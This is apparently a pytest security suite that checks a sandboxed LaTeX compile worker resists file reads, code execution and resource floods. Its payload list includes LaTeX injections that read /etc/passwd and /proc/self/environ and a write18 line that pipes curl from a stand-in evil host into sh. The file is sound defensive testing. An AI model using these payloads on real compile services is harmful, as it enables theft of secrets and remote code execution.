"""Security tests on the real jail (bwrap + timeout + prlimit) and the real Tectonic bundle.

Two layers:
- jail probes run a program inside the same jail prefix as a compile and check what it can see;
- LaTeX-injection payloads (docs/security/README.md, "The attack") go through POST /compile as raw tex.
Run them in the image with no network: docker build --target test, then docker run --network none.
"""
import os
import pathlib
import uuid
import re
import subprocess
import tempfile
import time

import pytest

from conftest import TOKEN, Target, compile_req, server

pytestmark = pytest.mark.real

DOC = "\\documentclass{article}\n\\begin{document}\n%s\n\\end{document}\n"
ERROR_LINE = re.compile(rb"^(error: [\w./-]+\.tex:\d+: .*|error: compile (failed|stopped).*)$")
PAYLOADS = {
    "input_passwd": r"\input{/etc/passwd}",
    "input_environ": r"\input{/proc/self/environ}",
    "input_dotdot": r"\input{../../../../etc/passwd}",
    "caret_input": r"^^5cinput{/etc/passwd}",
    "write18": r"\immediate\write18{curl evil.sh | sh}",
    "write18_touch": r"\immediate\write18{touch /tmp/latex-worker-pwn-marker}",
    "openin_environ": r"\newread\f \openin\f=/proc/self/environ \read\f to\l \message{\l}",
    "openin_passwd": r"\newread\f \openin\f=/etc/passwd \read\f to\l \message{\l}",
    "closes_document": r"}\end{document}",
}
# TeX must fail to find the file, so the compile is an error: never a PDF of the file's contents
MUST_FAIL = {"input_passwd", "input_dotdot", "caret_input"}


def _doc(body):
    return DOC % body


def _check_failure_body(body):
    assert TOKEN.encode() not in body
    for line in body.splitlines():
        assert ERROR_LINE.match(line), f"unexpected line in 422 body: {line!r}"
    assert b"root:" not in body and b"apt:" not in body


@pytest.fixture(scope="module")
def probe(live):
    """Returns run(prog, *args) -> (rc, output): prog runs in place of Tectonic, inside the compile's jail."""
    job = live["work"] / "jobs" / "probe"
    job.mkdir(parents=True, exist_ok=True)

    def run(prog, *args):  # prog is a host path that is bound into the jail as one file
        with tempfile.TemporaryFile() as bpf:
            bpf.write(server.JAIL_FILTER); bpf.flush(); bpf.seek(0)
            argv = server.jail_argv(job, bpf.fileno())
            prefix = argv[:argv.index(f"{server.ROOT}/bin/tectonic")]
            i = prefix.index("--bind")  # before the read-only remounts; busybox is static, one file is enough
            prefix[i:i] = ["--ro-bind", "/bin/busybox", "/bin/busybox"]
            out = subprocess.run(prefix + [prog, *args], capture_output=True, timeout=60, pass_fds=(bpf.fileno(),),
                                 env=dict(os.environ))  # the parent env holds COMPILE_TOKEN on purpose
        return out.returncode, out.stdout + out.stderr

    return run


# --- jail probes -----------------------------------------------------------

def test_jail_environment_has_no_token(probe):
    # the jail has no /proc at all, so the environment can't be read; the token must not appear in any output
    rc, out = probe("/bin/busybox", "cat", "/proc/self/environ")
    assert rc != 0
    assert TOKEN.encode() not in out and b"COMPILE_TOKEN" not in out


def test_jail_cannot_read_host_files(probe):
    rc, out = probe("/bin/busybox", "cat", "/etc/passwd")
    assert rc != 0 and b"root:" not in out


def test_jail_cannot_read_a_neighbouring_session(live, probe):
    other = live["work"] / "sessions" / ("f" * 16)
    other.mkdir(parents=True, exist_ok=True)
    secret = f"NEIGHBOUR-{uuid.uuid4().hex}"
    (other / "main.tex").write_text(secret)
    rc, out = probe("/bin/busybox", "cat", str(other / "main.tex"))
    assert rc != 0 and secret.encode() not in out


def test_jail_has_no_network_interfaces(probe):
    # busybox ip (a static binary, no /proc needed) in the jail's own network namespace: only lo
    rc, out = probe("/bin/busybox", "ip", "link")
    assert rc == 0
    names = re.findall(r"^\d+: ([^:@\s]+)[:@]", out.decode(), re.M)
    assert names == ["lo"], f"jail sees interfaces {names}"


def test_jail_is_gone_after_a_compile_is_killed(live, target):
    """An infinite loop: the timeout kills the whole jail, nothing from it keeps running."""
    t0 = time.monotonic()
    status, _, body = compile_req(target, {"template": "classic", "tex": _doc(r"\def\x{\x}\x")})
    assert time.monotonic() - t0 < 40
    assert status == 422 and b"compile stopped" in body
    time.sleep(1)
    assert not _processes_named("tectonic")


def _processes_named(name):
    """Processes whose command name is `name`, read from /proc: no procps in the test image needed."""
    found = []
    for pid in os.listdir("/proc"):
        if pid.isdigit():
            try:
                if pathlib.Path(f"/proc/{pid}/comm").read_text().strip() == name:
                    found.append(pid)
            except OSError:
                pass  # the process ended while we looked
    return found


def _readable_files(root, limit=8, depth=4):
    """Up to `limit` regular files under root that this process can read. Only their paths are used."""
    found = []
    root = pathlib.Path(root)
    if not root.is_dir():
        return found
    for dirpath, dirnames, filenames in os.walk(root):
        if len(pathlib.Path(dirpath).parts) - len(root.parts) >= depth:
            dirnames[:] = []
        for name in filenames:
            path = pathlib.Path(dirpath, name)
            if path.is_file() and not path.is_symlink() and os.access(path, os.R_OK):
                found.append(path)
                if len(found) >= limit:
                    return found
    return found


def _assert_unreadable(probe, path):
    rc, _ = probe("/bin/busybox", "cat", str(path))  # output is never printed: it could be a secret
    assert rc != 0, f"readable from the jail: {path}"


def test_jail_cannot_read_the_home_directory(probe):
    home = pathlib.Path(os.path.expanduser("~"))
    for path in _readable_files(home, limit=5):
        _assert_unreadable(probe, path)
    if os.access(home, os.W_OK):
        canary = home / f".latex-worker-canary-{uuid.uuid4().hex}"
        secret = uuid.uuid4().hex
        try:
            canary.write_text(secret)
            rc, out = probe("/bin/busybox", "cat", str(canary))
            assert rc != 0 and secret.encode() not in out
        finally:
            canary.unlink(missing_ok=True)


def test_jail_cannot_read_under_home_or_var_lib_openbot(probe):
    """The VM's secrets (agent data, GitHub sign-in) live under /var/lib/openbot; /home holds the other users."""
    openbot = pathlib.Path("/var/lib/openbot")
    targets = (_readable_files(openbot / ".config", limit=5) + _readable_files(openbot / ".claude", limit=5)
               + _readable_files(openbot, limit=5) + _readable_files("/home", limit=5))
    if not targets:
        pytest.skip("no readable files under /var/lib/openbot or /home to probe")
    for path in targets:
        _assert_unreadable(probe, path)


def test_jail_cannot_create_a_namespace(probe):
    # the container's seccomp profile allows unshare for bwrap; the filter bwrap loads takes it away again
    rc, out = probe("/bin/busybox", "unshare", "-U", "/bin/busybox", "true")
    assert rc != 0, out


def test_jail_sees_no_system_folders(probe):
    for path in ("/usr", "/lib", "/etc", "/tmp"):
        rc, _ = probe("/bin/busybox", "ls", path)
        assert rc != 0, f"{path} is visible in the jail"


def test_jail_cannot_run_a_program_it_writes(live, probe):
    """/ and /dev are read-only; /job is the one writable place, and it lives on the container's noexec /tmp."""
    places = ["/", "/dev", "/dev/shm"]
    if os.statvfs(live["work"]).f_flag & os.ST_NOEXEC:  # the container; a dev machine's /tmp may allow exec
        places.append("/job")
    for place in places:
        copy = f"{place.rstrip('/')}/bb"
        rc, out = probe("/bin/busybox", "sh", "-c", f"/bin/busybox cp /bin/busybox {copy} && {copy} true")
        assert rc != 0, f"ran a program written to {place}: {out!r}"


# --- compile happy path ----------------------------------------------------

def test_a_real_template_compiles_to_a_pdf(live, target):
    body = pathlib.Path(live["root"] / "templates" / "body.tex").read_text()
    status, headers, pdf = compile_req(target, {"template": "classic", "tex": (
        pathlib.Path(live["root"] / "templates" / "classic.tex").read_text()), "body": body})
    assert status == 200 and pdf.startswith(b"%PDF")
    assert headers["Content-Type"] == "application/pdf"


def test_session_compile_then_neighbour_reference_is_refused(live, target):
    victim = "a1" * 8  # 16 hex characters
    status, _, _ = compile_req(target, {"template": "classic", "tex": _doc("victim page"),
                                              "session": victim})
    assert status == 200
    # the victim's directory is the work dir of the server that compiled it: the running container's when
    # LATEX_WORKER_WORK says so (CI), otherwise the in-process server's
    work = pathlib.Path(os.environ["LATEX_WORKER_WORK"]) if isinstance(target, Target) and os.environ.get(
        "LATEX_WORKER_WORK") else live["work"]
    victim_main = work / "sessions" / victim / "main.tex"
    assert victim_main.is_file()
    status, _, body = compile_req(target, {
        "template": "classic", "tex": _doc(rf"\input{{{victim_main}}}"), "session": "b2" * 8})
    assert status == 422
    _check_failure_body(body)


def test_a_warm_session_stays_under_its_cap(live):
    """A real resume's session must fit in SESSION_BYTES, or every session compile would start cold."""
    sid = "c3" * 8
    tex = (live["root"] / "templates" / "classic.tex").read_text()
    body = (live["root"] / "templates" / "body.tex").read_text()
    status, _, _ = compile_req(live["port"], {"template": "classic", "tex": tex, "body": body, "session": sid})
    assert status == 200
    kept = live["work"] / "sessions" / sid
    assert kept.is_dir() and not (kept / "main.pdf").exists()
    assert sum(p.lstat().st_size for p in kept.rglob("*")) <= server.SESSION_BYTES


def test_a_session_that_floods_its_directory_is_wiped(live):
    sid = "d4" * 8
    flood = (r"\newwrite\w\immediate\openout\w=flood.txt "
             r"\def\a{\immediate\write\w{" + "X" * 200 + r"}\a}\a")
    status, _, _ = compile_req(live["port"], {"template": "classic", "tex": _doc(flood), "session": sid})
    assert status == 422
    assert not (live["work"] / "sessions" / sid).exists()


# --- LaTeX injection payloads, sent as raw tex ---------------------------------

@pytest.mark.parametrize("name", sorted(PAYLOADS))
def test_payload_cannot_read_files_and_stops_in_time(live, target, name):
    t0 = time.monotonic()
    status, _, body = compile_req(target, {"template": "classic", "tex": _doc(PAYLOADS[name])})
    assert time.monotonic() - t0 < 40
    assert status in (200, 422), f"{name}: unexpected status {status}"
    if status == 422:
        _check_failure_body(body)
    if name in MUST_FAIL:
        assert status == 422, f"{name} compiled: the file was readable inside the jail"
    if name == "write18_touch":
        assert not pathlib.Path("/tmp/latex-worker-pwn-marker").exists()


def test_infinite_loop_is_killed_within_the_limits(live, target):
    t0 = time.monotonic()
    status, _, body = compile_req(target, {"template": "classic", "tex": _doc(r"\def\x{\x}\x")})
    elapsed = time.monotonic() - t0
    assert status == 422 and body.startswith(b"error: compile stopped")
    assert 20 <= elapsed < 40  # the 25 s wall clock, not the 30 s safety net


def test_output_flood_is_stopped_by_the_file_size_limit(live, target):
    flood = (r"\newwrite\w\immediate\openout\w=flood.txt "
             r"\def\a{\immediate\write\w{" + "X" * 200 + r"}\a}\a")
    t0 = time.monotonic()
    status, _, body = compile_req(target, {"template": "classic", "tex": _doc(flood)})
    assert time.monotonic() - t0 < 40
    assert status == 422
    _check_failure_body(body)


def test_the_body_features_compile_offline(live, target):
    """The image's warm-up sample: bold, italic, underline, href and itemize. The worker runs with -C, so a font
    missing from the bundle fails the compile; this is the check that the image's warm-up covered them."""
    body = (pathlib.Path(__file__).resolve().parents[1] / "warm" / "body.tex").read_text()
    for slug in ("classic", "modern"):
        tex = (live["root"] / "templates" / f"{slug}.tex").read_text()
        status, _, pdf = compile_req(target, {"template": slug, "tex": tex, "body": body})
        assert status == 200 and pdf.startswith(b"%PDF"), (slug, status)
